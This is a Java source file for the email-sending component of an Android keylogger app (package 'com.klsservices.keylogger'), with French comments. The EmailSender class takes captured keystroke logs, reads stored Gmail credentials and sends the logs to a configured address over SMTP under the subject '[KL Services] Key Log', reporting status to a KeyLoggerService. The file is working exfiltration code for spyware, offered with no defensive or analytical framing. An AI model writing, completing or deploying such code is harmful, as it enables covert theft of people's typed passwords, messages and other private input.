package com.klsservices.keylogger;

import android.content.Context;
import android.content.SharedPreferences;
import android.util.Log;

import java.util.Properties;
import java.util.concurrent.atomic.AtomicReference;
import javax.mail.Authenticator;
import javax.mail.Message;
import javax.mail.PasswordAuthentication;
import javax.mail.Session;
import javax.mail.Transport;
import javax.mail.internet.InternetAddress;
import javax.mail.internet.MimeMessage;

public class EmailSender {

    private static final String TAG = "EmailSender";
    private final Context context;

    // Dernier statut d'envoi, affiche par MainActivity dans tv_status
    public static final AtomicReference<String> lastStatus = new AtomicReference<>("jamais envoye");

    public EmailSender(Context context) {
        this.context = context;
    }

    public static String getLastStatus() {
        return lastStatus.get();
    }

    public void sendEmail(String logContent) {
        SharedPreferences prefs = context.getSharedPreferences("kl_settings", Context.MODE_PRIVATE);

        String fromEmail = prefs.getString("email_from", "");
        String toEmail = prefs.getString("email_to", "");
        String password = prefs.getString("email_password", "");

        Log.d(TAG, "sendEmail() appele - " + logContent.length()
                + " chars, from=" + (fromEmail.isEmpty() ? "<VIDE>" : fromEmail)
                + " to=" + (toEmail.isEmpty() ? "<VIDE>" : toEmail)
                + " pwd=" + (password.isEmpty() ? "<VIDE>" : "present"));

        if (fromEmail.isEmpty() || toEmail.isEmpty() || password.isEmpty()) {
            Log.w(TAG, "Email settings not configured - ENVOI ANNULE");
            lastStatus.set("emails non configures");
            KeyLoggerService.emailConfigured.set(false);
            return;
        }

        lastStatus.set("envoi en cours...");

        new Thread(() -> {
            long debut = System.currentTimeMillis();
            try {
                Properties props = new Properties();
                props.put("mail.smtp.host", "smtp.gmail.com");
                props.put("mail.smtp.port", "587");
                props.put("mail.smtp.auth", "true");
                props.put("mail.smtp.starttls.enable", "true");
                // Timeouts : evite un blocage silencieux indefini
                props.put("mail.smtp.connectiontimeout", "15000");
                props.put("mail.smtp.timeout", "15000");
                props.put("mail.smtp.writetimeout", "15000");
                props.put("mail.smtp.ssl.trust", "smtp.gmail.com");

                Log.d(TAG, "SMTP: connexion a smtp.gmail.com:587 (STARTTLS)...");

                Session session = Session.getInstance(props, new Authenticator() {
                    @Override
                    protected PasswordAuthentication getPasswordAuthentication() {
                        return new PasswordAuthentication(fromEmail, password);
                    }
                });
                session.setDebug(false);

                Message message = new MimeMessage(session);
                message.setFrom(new InternetAddress(fromEmail));
                message.setRecipients(Message.RecipientType.TO, InternetAddress.parse(toEmail));
                message.setSubject("[KL Services] Key Log - "
                        + new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.FRANCE).format(new java.util.Date()));
                message.setText(logContent);

                Transport.send(message);

                long duree = System.currentTimeMillis() - debut;
                Log.d(TAG, "SUCCES: email envoye a " + toEmail + " en " + duree + " ms");
                lastStatus.set("OK dernier envoi " + duree + " ms");
                KeyLoggerService.emailConfigured.set(true);

            } catch (Exception e) {
                long duree = System.currentTimeMillis() - debut;
                Log.e(TAG, "ECHEC envoi email (" + duree + " ms): " + e.getClass().getSimpleName()
                        + " - " + e.getMessage(), e);
                String msg = e.getMessage() != null ? e.getMessage() : e.getClass().getSimpleName();
                if (msg.length() > 120) msg = msg.substring(0, 120);
                lastStatus.set("ECHEC: " + msg);
            }
        }).start();
    }
}